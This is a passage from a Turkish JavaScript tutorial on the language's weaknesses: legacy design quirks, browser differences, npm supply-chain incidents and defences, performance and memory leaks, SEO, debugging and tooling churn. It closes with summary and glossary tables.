## 8. Geriye dönük uyumluluğun bedeli

Web'de milyonlarca eski site hala çalışıyor ve çoğunun kodu yıllardır güncellenmedi. JavaScript'in bir davranışı bugün değiştirilse bu sitelerin bir kısmı bir gecede bozulur. Bu yüzden dili geliştiren komite (TC39) bir kural izler: **"web'i bozma"** (**don't break the web**). Yeni özellik eklenebilir, ama var olan davranış değiştirilmez.

Bunun bedeli, ilk yıllarda yapılmış tasarım hatalarının dilde kalmasıdır. Birkaç örnek:

- **`typeof null` sonucu `'object'`tir.** `null` "boş değer" anlamına gelir ve bir nesne değildir. Bu sonuç ilk sürümdeki bir uygulama hatasıdır; düzeltilmesi önerildi, ama eski kodları bozacağı için reddedildi.
- **`var` blok tanımaz.** Süslü parantezlerle çevrili bir bölüme **blok** denir. Eski `var` sözcüğüyle bir blok içinde oluşturulan değişken, bloğun dışından da görünür:

  ```js
  for (var i = 0; i < 3; i++) {}
  console.log(i) // → 3 (döngü bitti ama i hala erişilebilir)

  for (let j = 0; j < 3; j++) {}
  console.log(j) // → ReferenceError: j is not defined
  ```

  2015'te eklenen `let`, değişkeni bloğun içinde tutar. `var` ise eski kodlar için olduğu gibi kaldı.
- **Bildirilmemiş bir ada atama yapmak küresel değişken oluşturur.** `adSoyad = 'Ada'` satırında `adSoyad` daha önce `let`, `const` ya da `var` ile tanıtılmamışsa, normal (gevşek) modda JavaScript hata vermez; sessizce bütün programın görebildiği yeni bir **küresel** (**global**) değişken oluşturur. Bir yazım hatası, programın başka bir yerindeki veriyi bozabilir.
- **`with` deyimi ve `arguments` nesnesi.** İkisi de eski, hataya açık yapılardır; kodun hangi değişkene eriştiğini belirsiz hale getirebilirler. Yeni kodda kullanılmazlar ve katı mod bu davranışların bir kısmını kapatır.
- **`Date` nesnesinde aylar 0'dan başlar.** `new Date(2026, 0, 1)` 1 Ocak 2026'dır; `new Date(2026, 1, 1)` ise 1 Şubat. Günler 1'den, aylar 0'dan sayılır.

::: tip Akılda tutun
JavaScript'te eski hatalar silinmez; yanlarına daha iyi yeni seçenekler eklenir. Sizin işiniz yenisini kullanmaktır.
:::

Pratikte bu eski davranışlardan şöyle kaçınılır:

- **Katı modu kullanın.** **Katı mod** (**strict mode**), eski ve hataya açık davranışların bir kısmını kapatan bir çalışma biçimidir: Bildirilmemiş değişkene atama hata verir, `with` yasaklanır. Modüller ve sınıflar zaten her zaman katı moddadır. Ayrıntılar: [Katı mod (Strict Mode)](../02-basic-syntax/strict-mode).
- **`var` yerine `let` ve `const` kullanın.** İkisi de blok kurallarına uyar; `const` ayrıca değişkene yeniden değer atanmasını engeller.
- **Bir linter kullanın.** ESLint, uygun kurallar açıldığında `var` ya da `==` gibi eski kalıpları kod çalışmadan işaretler.
- **Tarihler için daha iyi bir araç seçin.** `Date`'in sorunlarını gidermek için tasarlanan **Temporal** adlı yeni tarih API'si Mart 2026'da standarda kabul edildi (Aşama 4) ve ES2027 baskısında yer alması bekleniyor. Node.js 26'da varsayılan olarak açıktır; tarayıcı desteği ise hala yayılmaktadır. Desteğin yaygınlaştığı ortamlarda Temporal'ı, öbür ortamlarda bir tarih kütüphanesini (date-fns, Day.js gibi) tercih edin.

## 9. Tarayıcı farklılıkları

JavaScript dilinin kuralları bir **standartta** yazılıdır; her tarayıcı bu standardı kendi **motoruyla** uygular. Chrome ve Edge V8'i, Firefox SpiderMonkey'i, Safari JavaScriptCore'u kullanır. Dilin yanında tarayıcıların sunduğu araçlar (konum alma, paylaşma, bildirim gösterme gibi) da ayrı standartlarla tanımlanır. Bu araçlara **API** (**Application Programming Interface**, uygulama programlama arayüzü) denir.

Tarayıcılar yeni özellikleri farklı hızlarda uygular. Bugün farklar 2000'lerdekinden çok daha azdır, ama yeni bir API'nin bütün tarayıcılara ulaşması aylar, bazen yıllar sürebilir. iOS'ta bu fark daha da belirleyicidir: Apple, iOS'taki tarayıcıların (AB gibi birkaç bölgedeki istisnalar dışında) Safari'nin motoru WebKit'i kullanmasını şart koşar. iPhone'da Chrome kullanan biri de pratikte Safari'nin desteklediği özelliklerle sınırlıdır.

Örneğin `navigator.share`, cihazın paylaşma menüsünü açan bir API'dir ve her tarayıcıda bulunmaz. Onu kontrol etmeden çağırmak, desteklemeyen tarayıcıda `TypeError` verir. Doğru yol, önce varlığını denetlemektir:

```js
if ('share' in navigator) {
  // Tarayıcı paylaşma menüsünü destekliyor
  navigator.share({ url: location.href })
} else {
  // Desteklemiyor: bunun yerine bağlantıyı panoya kopyalayan bir düğme gösterin
}
```

`'share' in navigator` ifadesi, `navigator` nesnesinde `share` adlı bir özellik olup olmadığını sorar. Böylece her tarayıcı yapabildiğinin en iyisini yapar.

::: tip Akılda tutun
"Bu tarayıcı hangisi?" diye değil, "Bu tarayıcı bunu yapabiliyor mu?" diye sorun.
:::

Tarayıcı farklarıyla başa çıkmanın yolları:

- **Özellik algılama** (**feature detection**): Yukarıdaki örnekte olduğu gibi, bir API'yi kullanmadan önce var olup olmadığını denetleyin. Tarayıcının adına ya da sürümüne bakmaktan çok daha güvenilirdir, çünkü doğrudan ihtiyacınız olan şeyi sorar.
- **Baseline ve MDN'e bakın.** **Baseline**, bir özelliğin bütün büyük tarayıcılarda ne zamandan beri desteklendiğini gösteren bir etikettir; MDN sayfalarında ve web.dev'de görünür. MDN'in uyumluluk tabloları ise tarayıcı tarayıcı ayrıntı verir.
- **Kodu dönüştürün.** **Babel** gibi bir **dönüştürücü** (**transpiler**), yeni sözdizimiyle yazdığınız kodu eski tarayıcıların anlayacağı eşdeğer koda çevirir.
- **Eksik özellikleri tamamlayın.** **Polyfill**, tarayıcıda eksik olan bir fonksiyonu JavaScript ile yeniden yazıp ekleyen koddur (core-js gibi). Sözdizimini değil, eksik fonksiyonları tamamlar.
- **İlerici iyileştirme uygulayın.** **İlerici iyileştirme** (**progressive enhancement**) yaklaşımında sayfanın temel işleri her tarayıcıda çalışır; yeni özellikler yalnızca destekleyen tarayıcılarda deneyimi zenginleştirir.

Ayrıntılar: [JavaScript sürümleri](./versions).

## 10. Bağımlılık ve tedarik zinciri riskleri

Başkalarının yazıp paylaştığı hazır kod parçalarına **paket** (**package**) denir. JavaScript dünyasında paketler **npm** adlı dev bir depoda toplanır. Projenizin çalışmak için ihtiyaç duyduğu paketler, projenin **bağımlılıklarıdır** (**dependencies**).

Sorun şuradadır: Eklediğiniz her paketin de kendi bağımlılıkları vardır, onların da kendi bağımlılıkları. Bağımlılığınızın bağımlılığına **geçişli bağımlılık** (**transitive dependency**) denir. Tipik bir proje, doğrudan eklediği birkaç paketin arkasında yüzlerce geçişli bağımlılık taşır. Bunların her biri, sizin hiç tanımadığınız biri tarafından yazılmış ve sizin bilgisayarınızda ve sunucunuzda çalışan koddur.

Bir saldırgan bu paketlerden birini ele geçirip içine zararlı kod koyarsa, o paketi kullanan herkese ulaşır. Buna **tedarik zinciri saldırısı** (**supply chain attack**) denir. Gerçek olaylardan bazıları:

| Olay | Ne oldu? |
| --- | --- |
| left-pad (Mart 2016) | Yalnızca 11 satırlık bir paketin sahibi paketi npm'den kaldırdı. Ona dolaylı yoldan bağlı binlerce projenin kurulumu ve derlemesi bir anda bozuldu. |
| event-stream (Kasım 2018) | Popüler bir paketin bakımını devralan kişi, pakete bir kripto para cüzdanı uygulamasını hedefleyen zararlı kod ekledi. |
| ua-parser-js (Ekim 2021) | Yayıncının npm hesabı ele geçirildi ve pakete zararlı sürümler yayımlandı. |
| colors ve faker (Ocak 2022) | Paketlerin sahibi kendi paketlerini bilerek bozdu; onları kullanan projeler çalışmaz oldu. |
| chalk, debug ve diğerleri (Eylül 2025) | Bir oltalama (phishing) e-postasıyla yayıncının hesabı ele geçirildi. Haftada toplam milyarlarca kez indirilen paketlere zararlı sürümler yayımlandı. |
| "Shai-Hulud" (Eylül 2025) | Kendini kopyalayarak yayılan bir solucan, bulaştığı bilgisayarlardaki npm erişim anahtarlarını çalıp onlarla yüzlerce pakete daha bulaştı. |

::: tip Akılda tutun
Kurduğunuz her paket, sizin adınıza çalışan yabancı bir koddur. Ne kadar az ve ne kadar bilinçli, o kadar güvenli.
:::

Bu riskleri azaltmanın yolları:

- **Kilit dosyasını depoya ekleyin.** `package-lock.json` (**kilit dosyası**, **lock file**), kurulan her paketin, geçişli olanlar dahil, tam sürümünü kaydeder. Böylece herkes aynı kodu kurar ve sürüm habersizce değişmez.
- **Sunucuda ve otomatik testlerde `npm ci` kullanın.** `npm install` gerekirse kilit dosyasını günceller; `npm ci` ise kilit dosyasına harfiyen uyar, uymayan bir durum varsa durur. Otomatik derleme ortamlarında (**CI**, sürekli entegrasyon) beklenmedik bir sürümün sızmasını böyle önlersiniz.
- **Bağımlılık sayısını düşük tutun.** Birkaç satırla yazabileceğiniz bir iş için paket eklemeyin. Her paket, güvenmeniz gereken bir kişi daha demektir.
- **Bilinen açıkları izleyin.** `npm audit`, kurulu paketlerde bilinen güvenlik açıklarını listeler. Dependabot ya da Renovate gibi araçlar, güncellemeleri sizin için otomatik olarak önerir.
- **npm hesabınızı koruyun.** Paket yayımlıyorsanız hesabınızda **iki aşamalı doğrulama** (**two-factor authentication**) kullanın. Yukarıdaki olayların çoğu, ele geçirilen hesaplarla başladı.
- **Kaynağı doğrulanabilen paketleri tercih edin.** npm'deki **köken bilgisi** (**provenance**) ve **güvenilir yayınlama** (**trusted publishing**), bir paket sürümünün hangi kaynak koddan ve hangi otomatik derleme sürecinden çıktığını doğrulanabilir hale getirir.
- **Yeni sürümleri hemen kurmayın.** Zararlı sürümler genellikle birkaç saat ya da gün içinde fark edilip kaldırılır. Yeni çıkan bir sürümü kurmadan önce bir süre beklemek, sizi bu pencereden korur.

## 11. Performans sınırları

C, C++ ve Rust gibi diller **önceden derlenir**: Kod, program çalıştırılmadan önce işlemcinin doğrudan anlayacağı **makine koduna** çevrilir. JavaScript ise kod çalışırken makine koduna çevrilir. Bu işi **JIT derleyicisi** (**just-in-time compiler**, "tam zamanında" derleyici) yapar: Kodu çalıştırırken izler, sık çalışan kısımlarını tespit eder ve onları hızlı makine koduna dönüştürür.

Modern JIT derleyicileri çok hızlıdır; çoğu web ve sunucu uygulamasında JavaScript'in hızı darboğaz değildir. Yine de bazı sınırlar vardır:

- **Yoğun sayısal hesaplamada** (görüntü işleme, fizik simülasyonu, şifreleme) önceden derlenen dillerin gerisinde kalır.
- **Isınma süresi ister.** JIT derleyicisi hangi kodun sık çalıştığını görmek için bir süre gözlem yapar. Bu döneme **ısınma** (**warm-up**) denir. Birkaç saniyede işini bitiren kısa ömürlü programlarda bu kazanç tam olarak ortaya çıkmaz.
- **Daha fazla bellek kullanır.** Nesnelere çalışma anında özellik eklenip çıkarılabildiği için motorun ek bilgi tutması gerekir.
- **Kısa duraklamalar yaşanabilir.** Kullanılmayan belleği temizleyen **çöp toplayıcı** (**garbage collector**) zaman zaman çok kısa duraklamalara yol açar. Bir milisaniyenin bile önemli olduğu **katı gerçek zamanlı** (**hard real-time**) sistemlerde (uçak kontrolü, tıbbi cihaz) JavaScript bu yüzden uygun değildir.

::: tip Akılda tutun
JavaScript çoğu iş için yeterince hızlıdır. Sınıra yalnızca yoğun hesaplamada ve milisaniyelerin kritik olduğu sistemlerde dayanırsınız.
:::

Performans gerçekten sorun olduğunda:

- **Önce algoritmayı düzeltin.** Doğru algoritma ve veri yapısı seçmek, çoğu zaman dil değiştirmekten çok daha büyük kazanç sağlar.
- **Sık çalışan kodda nesneleri tutarlı tutun.** Motor, hep aynı özelliklere aynı sırayla sahip nesneleri çok daha hızlı işler. Sık çalışan bir döngüde nesnelere rastgele özellik eklemek bu optimizasyonu bozar.
- **Ağır kısımları başka bir dile taşıyın.** Tarayıcıda WebAssembly, Node.js'te C++ ya da Rust ile yazılmış **yerel eklentiler** (**native addons**) kullanılabilir. Uygulamanın geri kalanı JavaScript'te kalır.

## 12. Bellek sızıntıları

JavaScript'te belleği elle ayırıp serbest bırakmazsınız. Bunu **çöp toplayıcı** yapar ve kuralı basittir: Programın hiçbir yerinden **ulaşılamayan** bir nesne artık gereksizdir ve silinir. Ulaşılabilen bir nesneye ise dokunulmaz, çünkü belki hala kullanılacaktır.

**Bellek sızıntısı** (**memory leak**), işinize artık yaramayan bir nesnenin bir yerden hala ulaşılabilir kalmasıdır. Çöp toplayıcı onu silemez; bu tür nesneler biriktikçe program giderek daha çok bellek kullanır, yavaşlar ve sonunda çökebilir. Sık görülen nedenler:

```js
// 1) Kaldırılmayan olay dinleyicisi
window.addEventListener('resize', buyukNesneyiKullananFonksiyon)

// 2) Durdurulmayan zamanlayıcı
const id = setInterval(() => guncelle(veri), 1000)
// clearInterval(id) unutuldu

// 3) Sınırsız büyüyen önbellek
const onbellek = new Map()
function getir(anahtar) {
  if (!onbellek.has(anahtar)) onbellek.set(anahtar, pahaliHesap(anahtar))
  return onbellek.get(anahtar)
}
```

1. **Olay dinleyicisi:** `addEventListener`, pencere boyutu her değiştiğinde çalışacak bir fonksiyon kaydeder. Tarayıcı bu fonksiyonu, siz kaldırana kadar saklar; fonksiyonun kullandığı büyük nesne de onunla birlikte bellekte kalır. Bu kod bir kez değil, örneğin her sayfa geçişinde çalışıyorsa, her seferinde yeni bir kopya birikir.
2. **Zamanlayıcı:** `setInterval`, verilen fonksiyonu her saniye çalıştırır ve `clearInterval` ile durdurulana kadar sürer. Fonksiyon `veri`'ye eriştiği için `veri` de silinemez.
3. **Önbellek:** **Önbellek** (**cache**), pahalı bir hesabın sonucunu tekrar kullanmak için saklar. Hiçbir zaman silinmeyen bir önbellek, gelen her yeni anahtarla büyür.

Dördüncü sık neden de sayfadan kaldırılmış ama JavaScript'teki bir değişkende hala tutulan HTML öğeleridir. Bunlara **kopuk DOM öğeleri** (**detached DOM elements**) denir.

::: tip Akılda tutun
Çöp toplayıcı "kullanılmayanı" değil, "ulaşılamayanı" siler. Başlattığınız her şeyi işiniz bitince durdurun.
:::

Sızıntıları önlemek ve bulmak için:

- **Dinleyicileri kaldırın.** İşi biten dinleyiciyi `removeEventListener` ile kaldırın ya da dinleyiciyi bir `AbortController` sinyaliyle kaydedip tek bir `abort()` çağrısıyla hepsini birden kaldırın.
- **Zamanlayıcıları durdurun.** `setInterval` ile başlattığınız her zamanlayıcı için, işi bitince `clearInterval` çağırın.
- **Önbelleğe sınır koyun.** Önbelleğin tutabileceği en fazla öğe sayısını belirleyin ve sınır aşılınca en eski öğeleri silin. Anahtarı bir nesne olan önbellekler için `WeakMap` kullanın: `WeakMap` anahtar nesneyi ulaşılabilir tutmaz, nesne başka yerde kullanılmayınca kaydı da kendiliğinden kaybolur.
- **Belleği ölçün.** Tarayıcının geliştirici araçlarındaki **Memory** panelinden bir **yığın anlık görüntüsü** (**heap snapshot**) alın. Bu, o anda bellekte duran bütün nesnelerin dökümüdür. Bir işlemi birkaç kez tekrarlayıp görüntüleri karşılaştırınca sürekli artan nesneler sızıntıyı ele verir.

## 13. SEO, erişilebilirlik ve yükleme performansı

Bazı web uygulamaları sayfanın neredeyse bütün içeriğini tarayıcıda, JavaScript ile oluşturur. Sunucu yalnızca boş bir HTML iskeleti ve büyük bir JavaScript dosyası gönderir. Bu tür uygulamalara **tek sayfa uygulaması** (**single-page application**, SPA) denir. Bu yaklaşımın bazı bedelleri vardır:

- **İlk ekran boş kalabilir.** JavaScript indirilip çalışana kadar kullanıcı boş bir sayfa görür. Yavaş bir bağlantıda bu birkaç saniye sürebilir.
- **Arama motorları içeriği göremeyebilir.** **Arama motoru optimizasyonu** (**Search Engine Optimization**, SEO), sitenin arama sonuçlarında iyi görünmesi için yapılan çalışmalardır. Google'ın tarayıcısı JavaScript'i çalıştırabilir, ama bazı arama motorları ve bağlantı önizlemesi oluşturan sosyal medya botları çalıştırmaz. Onlar yalnızca boş iskeleti görür.
- **Büyük dosyalar yavaş cihazları zorlar.** Uygulamanın kodu genellikle tek bir büyük **paket** (**bundle**) halinde gönderilir. Ucuz bir telefonda bu kodu ayrıştırmak ve çalıştırmak, indirmekten bile uzun sürebilir.
- **Erişilebilirlik bozulabilir.** Düğme yerine tıklanabilir bir kutu kullanmak gibi hatalar, görme engelli kullanıcıların kullandığı **ekran okuyucuların** (**screen readers**) sayfayı anlamasını engeller.

::: tip Akılda tutun
Kullanıcıya önce anlamlı HTML'i gönderin; JavaScript'i gerçekten gerektiği kadar ekleyin.
:::

Bu sorunları gidermenin yolları:

- **Sayfayı sunucuda oluşturun.** **Sunucu tarafında oluşturma** (**server-side rendering**, SSR) ya da sayfaları önceden dosyaya dönüştüren **statik site üretimi** (**static site generation**, SSG) ile tarayıcıya içi dolu bir HTML gönderilir. Kullanıcı içeriği hemen görür, arama motorları da okuyabilir.
- **Kodu bölün ve gerektiğinde yükleyin.** **Kod bölme** (**code splitting**) ile büyük paket parçalara ayrılır; **tembel yükleme** (**lazy loading**) ile her parça ancak gerektiği anda indirilir. Kullanıcı yalnızca o an baktığı sayfanın kodunu bekler.
- **Anlamsal HTML kullanın.** Düğme için `<button>`, bağlantı için `<a>` gibi doğru öğeleri kullanın; gerektiğinde ARIA öznitelikleriyle ek bilgi verin. Ekran okuyucular sayfayı bu bilgilerle anlar.
- **Ölçün.** Google'ın **Core Web Vitals** ölçütleri, sayfanın ne kadar hızlı göründüğünü ve tepki verdiğini sayılarla gösterir.

Ayrıntılar: [Client-Side JavaScript](./client-side-javascript).

## 14. JavaScript devre dışı kalabilir ya da yüklenemeyebilir

JavaScript'in her zaman çalışacağını varsaymak güvenli değildir:

- Kullanıcı tarayıcı ayarlarından JavaScript'i kapatmış olabilir.
- Bir reklam engelleyici ya da güvenlik eklentisi betiklerinizi engelleyebilir.
- Zayıf bir mobil bağlantıda JavaScript dosyası yarıda kesilebilir ya da hiç inmeyebilir.
- Kodunuzdaki yakalanmamış tek bir hata, o betiğin geri kalanının çalışmasını durdurur.

Sayfanın her şeyi JavaScript'e bağlıysa bu durumların hepsinde kullanıcı işe yaramaz bir ekranla karşılaşır.

::: tip Akılda tutun
Sayfanın en önemli işi (içeriği okumak, formu göndermek) JavaScript olmadan da yapılabilmeli.
:::

Çözüm, 9. bölümde tanıdığımız **ilerici iyileştirmedir**: Temel içerik ve formlar düz HTML ile çalışır; JavaScript yalnızca deneyimi iyileştirir. Örneğin bir arama formu JavaScript yoksa sayfayı yenileyerek sonuçları getirir, JavaScript varsa sayfayı yenilemeden anında sonuç gösterir. JavaScript gerçekten zorunluysa, `<noscript>` öğesiyle kullanıcıya JavaScript'i açması gerektiğini söyleyen bir mesaj gösterebilirsiniz.

## 15. Hata ayıklama zorlukları

Programdaki hataları bulup gidermeye **hata ayıklama** (**debugging**) denir. JavaScript'te bu iş bazı durumlarda zorlaşır:

- **Küçültülmüş kod okunmaz.** Siteye yüklenen kod genellikle küçültülür: boşluklar silinir, `toplamFiyat` gibi adlar `a` gibi tek harflere dönüşür. Kullanıcının tarayıcısında oluşan bir hata, "1. satırın 48213. karakterinde, `a` fonksiyonunda" gibi anlamsız bir yer gösterir.
- **Asenkron kodda iz kopabilir.** Bir hata oluştuğunda JavaScript, o noktaya hangi fonksiyon çağrılarıyla gelindiğini gösteren bir liste üretir. Buna **yığın izi** (**stack trace**) denir. Asenkron bir işin hatasında bu liste, işi başlatan koda kadar geri gitmeyebilir.
- **Hata, nedeninden uzakta ortaya çıkar.** 2. bölümdeki `'0105'` örneğini hatırlayın: Hatanın nedeni veriyi okuyan satırdır, ama sorun ancak çok sonra, sonucu ekrana yazan yerde fark edilir.

Bu zorlukları aşmanın araçları:

- **Kaynak haritaları** (**source maps**): Küçültülmüş kodun her parçasını, sizin yazdığınız özgün dosyadaki satıra eşleyen dosyalardır. Geliştirici araçları ve hata izleme servisleri bu haritayla hatayı sizin kodunuzda, doğru satırda gösterir.
- **Geliştirici araçlarının hata ayıklayıcısı:** Koda bir **kesme noktası** (**breakpoint**) koyduğunuzda program o satırda durur; değişkenlerin o anki değerlerine bakabilir, kodu adım adım ilerletebilirsiniz. Modern tarayıcılar asenkron işlerin yığın izlerini de birleştirip gösterir.
- **Hata izleme servisleri:** Sentry gibi servisler, kullanıcıların tarayıcısında oluşan hataları toplayıp size raporlar. Aksi halde bu hataların çoğundan hiç haberiniz olmaz.
- **Hatanın nedenini zincirleyin:** ES2022'den beri bir hatayı başka bir hatanın sonucu olarak oluşturabilirsiniz: `new Error('Sipariş kaydedilemedi', { cause: asilHata })`. Böylece "ne oldu" ile "neden oldu" bilgisi birlikte taşınır.

## 16. Hızla değişen ekosistem ve araç karmaşası

JavaScript dünyası çok hızlı değişir. Bir yıl önce önerilen framework, derleme aracı ya da yöntem bugün yerini başkasına bırakmış olabilir. Tek bir projede bile birçok ayrı aracın birlikte çalışması gerekebilir:

- **Paket yöneticisi** (npm, pnpm): Bağımlılıkları kurar.
- **Paketleyici** (**bundler**, örneğin Vite): Dosyaları tarayıcıya gönderilecek paketlere dönüştürür.
- **Derleyici** (örneğin TypeScript): Kodu dönüştürür ve tipleri denetler.
- **Linter** ve **biçimlendirici** (**formatter**, örneğin Prettier): Hataya açık kalıpları ve yazım düzenini denetler.
- **Test aracı** (örneğin Vitest): Kodu otomatik olarak dener.

Her birinin kendi yapılandırma dosyası, kendi sürümü ve kendi güncellemeleri vardır. Yeni başlayan biri için bu kalabalık, dilin kendisinden daha korkutucu olabilir. Bu duruma şakayla **"JavaScript yorgunluğu"** (**JavaScript fatigue**) denir.

::: tip Akılda tutun
Her yeni aracı öğrenmek zorunda değilsiniz. Olgun bir araç seçin ve onu iyi tanıyın.
:::

Bu karmaşayı yönetmek için:

- **Olgun ve iyi belgelenmiş araçları seçin.** Geniş bir topluluğu olan araçların sorunları çoktan çözülmüş, soruları çoktan yanıtlanmıştır.
- **Hazır yapılandırma sunan araçları kullanın.** Vite gibi araçlar, hiç ayar yapmadan çalışacak makul varsayılanlarla gelir.
- **Resmi proje şablonlarıyla başlayın.** Framework'lerin kendi başlangıç şablonları, araçları birbiriyle uyumlu biçimde hazır kurar.
- **Her yeniliğin peşinden koşmayın.** Bir araç gerçek bir sorununuzu çözmüyorsa, ona geçmek için yalnızca yeni olması yeterli bir neden değildir.

## Özet tablo

| Dezavantaj | Belirtisi | Önlem |
| --- | --- | --- |
| İstemci güvenliği | Kod herkese açık ve değiştirilebilir; XSS ile yabancı kod çalışır | Sunucuda doğrulama, `textContent`, sanitizer, CSP, `HttpOnly` çerez |
| Tip hataları | Çalışma anında `TypeError` ya da sessizce yanlış sonuç | TypeScript, linter, testler, dış veride şema doğrulaması |
| Tip zorlaması | `'10' + 1` sonucunun `'101'` olması | `===`, açık dönüşüm (`Number()`), `Number.isNaN` |
| Ondalıklı sayılar | `0.1 + 0.2` sonucunun `0.3` çıkmaması | Kuruş cinsinden tam sayı, ondalık kütüphanesi, `BigInt` |
| Tek iş parçacığı | Donan arayüz, bekleyen sunucu istekleri | Web Worker, `worker_threads`, işi bölme, WebAssembly |
| Asenkron karmaşıklık | Kaybolan hatalar, yanlış sırada gelen sonuçlar | `async`/`await`, hata yakalama, `Promise.all`, `AbortController` |
| `this`'in değişken anlamı | Metot başka koda verilince `this`'in kaybolması | Sarmalama (`() => sayac.artir()`) ya da `bind` |
| Eski tasarım hataları | `typeof null`, `var`, istemeden oluşan küresel değişken | Katı mod, `let`/`const`, linter |
| Tarayıcı farkları | Bazı tarayıcılarda eksik API'ler | Özellik algılama, Baseline, transpiler, polyfill |
| Bağımlılık riski | Zararlı ya da bozuk paket sürümleri | Kilit dosyası, `npm ci`, az bağımlılık, `npm audit`, iki aşamalı doğrulama |
| Performans sınırları | Yoğun hesaplamada yavaşlık | Doğru algoritma, WebAssembly, yerel eklentiler |
| Bellek sızıntıları | Zamanla artan bellek kullanımı | Dinleyici ve zamanlayıcı temizliği, sınırlı önbellek, `WeakMap`, heap snapshot |
| SEO ve yükleme | Boş ilk ekran, büyük paketler, erişilemeyen bileşenler | SSR/SSG, kod bölme, anlamsal HTML |
| JavaScript'in çalışmaması | İşe yaramayan sayfa | İlerici iyileştirme |
| Hata ayıklama | Okunmaz yığın izleri, nedeninden uzak hatalar | Kaynak haritaları, kesme noktaları, hata izleme, `cause` |
| Araç karmaşası | Yapılandırma yükü, sürekli değişen araçlar | Olgun araçlar, hazır şablonlar, seçici olmak |

## Terimler

| Türkçe | İngilizce | Açıklama |
| --- | --- | --- |
| İstemci | Client | Kullanıcının cihazında çalışan taraf; web'de tarayıcı. |
| Siteler arası betik çalıştırma | Cross-Site Scripting (XSS) | Saldırganın bir siteye kendi betiğini sokup ziyaretçilerin tarayıcısında çalıştırması. |
| İçerik Güvenliği Politikası | Content Security Policy (CSP) | Sayfanın hangi kaynaklardan betik yükleyebileceğini sınırlayan HTTP başlığı. |
| Temizleyici | Sanitizer | HTML'den kod çalıştırabilen tehlikeli öğe ve öznitelikleri ayıklayan araç. |
| Küçültme | Minification | Kodun boşluklarının silinip adlarının kısaltılarak küçültülmesi. |
| Tip zorlaması | Type coercion | JavaScript'in bir değeri kendiliğinden başka bir tipe çevirmesi. |
| Statik analiz aracı | Linter | Kodu çalıştırmadan hata ve hataya açık kalıpları bulan araç. |
| Kayan noktalı sayı | Floating-point number | IEEE 754 standardına göre, sınırlı hassasiyetle saklanan ondalıklı sayı. |
| İş parçacığı | Thread | Komutları sırayla yürüten çalışma birimi. |
| Uzun görev | Long task | Ana iş parçacığını 50 ms'den uzun meşgul eden görev. |
| Geri çağırma fonksiyonu | Callback | Bir iş bitince çalıştırılmak üzere başka bir koda verilen fonksiyon. |
| Geri çağırma cehennemi | Callback hell | İç içe geri çağırmaların okunmaz hale gelmesi. |
| Yarış durumu | Race condition | Sonucun, işlemlerin bitiş sırasına bağlı olarak değişmesi. |
| Özellik algılama | Feature detection | Bir API'yi kullanmadan önce var olup olmadığını denetlemek. |
| Dönüştürücü | Transpiler | Yeni sözdizimiyle yazılmış kodu eski ortamların anlayacağı koda çeviren araç. |
| İlerici iyileştirme | Progressive enhancement | Temel işleri HTML ile sağlayıp JavaScript'le zenginleştirme yaklaşımı. |
| Geçişli bağımlılık | Transitive dependency | Bağımlılığınızın bağımlılığı. |
| Tedarik zinciri saldırısı | Supply chain attack | Bağımlılıklar üzerinden uygulamaya zararlı kod sokma. |
| Kilit dosyası | Lock file | Kurulan her paketin tam sürümünü kaydeden dosya (`package-lock.json`). |
| Bellek sızıntısı | Memory leak | Artık gereksiz olan bir nesnenin ulaşılabilir kalıp silinememesi. |
| Yığın anlık görüntüsü | Heap snapshot | Bellekteki nesnelerin belirli bir andaki dökümü. |
| Sunucu tarafında oluşturma | Server-side rendering (SSR) | Sayfanın HTML'inin tarayıcı yerine sunucuda üretilmesi. |
| Yığın izi | Stack trace | Hataya hangi fonksiyon çağrılarıyla gelindiğini gösteren liste. |
| Kaynak haritası | Source map | Küçültülmüş kodu özgün kaynak satırlarına eşleyen dosya. |

## Özet

::: tip Özet
- Tarayıcıya giden kod kullanıcının elindedir: Gizli bilgi koymayın, her şeyi sunucuda doğrulayın; XSS'e karşı `textContent`, sanitizer ve CSP kullanın.
- Dinamik ve zayıf tipleme, hataları çalışma anına bırakır ve şaşırtıcı dönüşümlere yol açar. `===`, açık dönüşüm ve TypeScript bu hataları önler.
- Sayılar ikili tabanda, sınırlı hassasiyetle saklanır. Para hesaplarını kuruş cinsinden tam sayılarla yapın.
- Kod tek bir ana iş parçacığında çalışır; uzun işler arayüzü dondurur. Ağır işi Worker'a taşıyın ya da parçalara bölün.
- Asenkron kodda her hatayı yakalayın, bağımsız işleri birlikte başlatın, eskiyen işleri iptal edin.
- Metodu başka koda verirken `this` kaybolabilir; sarmalayın ya da `bind` ile bağlayın.
- Eski tasarım hataları, tarayıcı farkları, bağımlılık riskleri, bellek sızıntıları, SEO ve araç karmaşası da bilinçli önlemlerle yönetilir.
:::

## Kaynaklar

- [OWASP: Cross Site Scripting Prevention Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/Cross_Site_Scripting_Prevention_Cheat_Sheet.html)
- [MDN: Content Security Policy](https://developer.mozilla.org/docs/Web/HTTP/CSP)
- [MDN: Equality comparisons and sameness](https://developer.mozilla.org/docs/Web/JavaScript/Guide/Equality_comparisons_and_sameness)
- [web.dev: Optimize long tasks](https://web.dev/articles/optimize-long-tasks)
- [MDN: Memory management](https://developer.mozilla.org/docs/Web/JavaScript/Memory_management)
- [npm Docs: Generating provenance statements](https://docs.npmjs.com/generating-provenance-statements)
